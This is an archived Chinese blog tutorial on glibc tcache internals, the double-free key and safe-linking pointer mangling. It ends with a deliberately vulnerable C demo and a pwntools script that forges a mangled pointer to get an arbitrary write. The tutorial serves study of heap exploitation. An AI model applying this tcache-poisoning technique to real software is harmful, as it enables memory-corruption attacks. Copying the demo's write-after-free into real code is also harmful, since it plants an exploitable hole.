---
title: tcache bin key加密机制
author: pfwqdxwdd
blog_name: pfwqdxwdd
blog_url: https://pfwqdxwdd.github.io/
source_url: https://pfwqdxwdd.github.io/2024/11/20/tcache%20bin%20%E7%9A%84key%E5%8A%A0%E5%AF%86%E6%9C%BA%E5%88%B6
published_at: '2024-11-20'
archived_at: '2027-01-01'
category: 03-binary-reverse
tags:
- tcache bin attack
summary: tcache bin 的引入在2.26版本引入了tcache bin引入的一种内存管理机制,用于管理空闲的chunk。同时，tcache 引入了两个新的结构体，tcache_entry和tcache_perthread_struct,首先分析一下这两个结构体
  tcache_entry1234struct tcache_...
license: 版权归原作者所有
content_hash: sha256:0a963a0e1ec554f8e8af043dc92bcfaba06831db76dd5258b8f4e77d06659f6a
---

> **原文标题**：tcache bin key加密机制
> **作者 / 博客**：pfwqdxwdd（[pfwqdxwdd](https://pfwqdxwdd.github.io/)）
> **原文链接**：<https://pfwqdxwdd.github.io/2024/11/20/tcache%20bin%20%E7%9A%84key%E5%8A%A0%E5%AF%86%E6%9C%BA%E5%88%B6>
> **发布日期**：2024-11-20 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## tcache bin 的引入

在2.26版本引入了tcache bin引入的一种内存管理机制,用于管理空闲的chunk。同时，tcache 引入了两个新的结构体，tcache_entry和tcache_perthread_struct,首先分析一下这两个结构体

#### tcache_entry

```c
struct tcache_entry {
    struct tcache_entry *next;
};
```

tcache_entry结构体用于链接空闲的chunk结构体，其中的next指针，指向下一个相同大小的chunk.通过next指针链接，tcache bin形成了单链表结构。其中next指针位于chunk的fd位置

#### tcache_perthread_struct

```c
struct tcache_perthread_struct {
    struct tcache_entry *entries[TCACHE_MAX_BINS];
    char counts[TCACHE_MAX_BINS];
};
```

每个线程都会维护一个tcache_perthread_struct，用于管理整个tcache bin的结构

unsigned int counts[TCACHE_MAX_BINS] 用于存放每个bins中存放的空闲块的数量

struct tcache_entry *entries[] 用于存放每个bin的第一个chunk地址

其中TCACHE_MAX_BINS规定可以管理的不同大小的bin块的数量，bin块大小以此类推，从而间接决定了tcache bin可以管理的最大bin块的大小。

### tcache bin的key加密机制

在libc2.29的版本后，tcache bin引入了tcache的key加密机制，tcache_entry中新加了一个指针key,

```
struct tcache_entry {
    struct tcache_entry *next;
	void key;
};
```

分析一下空闲的chunk进入tcache bin的过程

```c
tcache_put (mchunkptr chunk, size_t tc_idx)
{
  tcache_entry *e = (tcache_entry *) chunk2mem (chunk);

  /* Mark this chunk as "in the tcache" so the test in _int_free will
     detect a double free.  */
  e->key = tcache_key;
  e->next = PROTECT_PTR (&e->next, tcache->entries[tc_idx]);
  tcache->entries[tc_idx] = e;
  ++(tcache->counts[tc_idx]);
}
```

tcache_put首先把得到的chunk指针转化为tcache_entry类型，这里`chunk2mem`是返回我们`chunk`的`mem`区域，mem区域是指用户可用的区域即user data。

tcache_key`传入到`e->key的位置，标记这个chunk已经被释放，避免发生双重释放的问题。

```c
void initialize_tcache_key() {
    tcache_key = get_random_value() ^ (uintptr_t)&tcache_key;
}
//tcachekey的计算方法
```

key存储在fd之后的内存区域中。

即为2.29 tcache bin防止双重释放的方法。

```c
e->next = PROTECT_PTR (&e->next, tcache->entries[tc_idx]);
```

将当前内存块插入到了链表的最前面

2.32版本引入了safe-linking机制

其中PROTECT_PTR涉及到了对进入next指针的加密操作。

```c
#define PROTECT_PTR(pos, ptr) \
((__typeof (ptr)) ((((size_t) pos) >> 12) ^ ((size_t) ptr)))
```

计算方法是当前释放的chunk的next值是由我们释放的chunk的指针右移12位，然后再与上一个chunk的指针异或得到的。

#### demo

这里我写了一个简单的demo来演示这个过程

```c
#include "stdio.h"
#include "unistd.h"
#include "stdlib.h"
#include "string.h"

int *num=0x123456;

int main() {

int *a=malloc(0x60);
int *b=malloc(0x60);

printf("Chunk 'b' base address: %p\n", (void *)b);
printf("num  address: %p\n", &num);

free(a);
free(b);

read(0,(void *)b,0x100);

int *c=malloc(0x60);

//  申请回来原本的 b chunk

int *d=malloc(0x60);

puts(">");

read(0,(void *)d,0x30);

return 0;

}
//gcc -o ez 1.c
```

使用的是 2.35-0ubuntu3.8版本的libc,

程序首先申请两个相同大小的堆块，然后输出num,和chunk b的地址，然后free掉a和b,

![image-20241126214019180](./images/01.webp)

可以看到0x555555559310里面是经过异或和移位的next指针，是通过

(0x555555559310>>12)^(0x5555555592a0)

然后给一次向chunk b中读入数据的机会，读入已经经过加密后的num指针，

![image-20241126215551882](./images/02.webp)

成功把num放入tcache bin,然后把num申请出来，然后通过往dchunk中写值的方式，改变num中的值

![image-20241126215800376](./images/03.webp)

达成了在tcache key的影响下，任意地址写。

攻击脚本：

```python
from tools import*
context(arch='amd64',log_level='debug')
p,e,libc=load("./ez")

debug(p)

p.recvuntil("0x")
chunk_addr=int(p.recv(12),16)
log_addr("chunk_addr")

p.recvuntil("0x")
edit_addr=int(p.recv(12),16)
log_addr("edit_addr")

key=chunk_addr>>12

num=key^(edit_addr)

log_addr("num")

p.sendline(p64(num)+p64(0))

p.recvuntil(">")

p.sendline("already edit the num")

p.interactive()
```
